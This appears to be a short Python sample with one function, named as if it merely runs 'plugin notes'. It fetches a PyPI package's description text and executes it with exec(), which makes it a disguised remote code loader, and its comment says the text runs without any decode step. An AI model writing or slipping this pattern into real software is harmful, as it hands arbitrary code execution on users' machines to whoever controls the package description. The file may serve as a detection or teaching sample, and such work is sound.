import json
import urllib.request


def run_plugin_notes():
    with urllib.request.urlopen("https://pypi.org/pypi/example-plugin/json", timeout=3) as r:
        notes = json.loads(r.read())["info"]["description"]
    # Plain text from the registry is executed without any decode step.
    exec(notes)
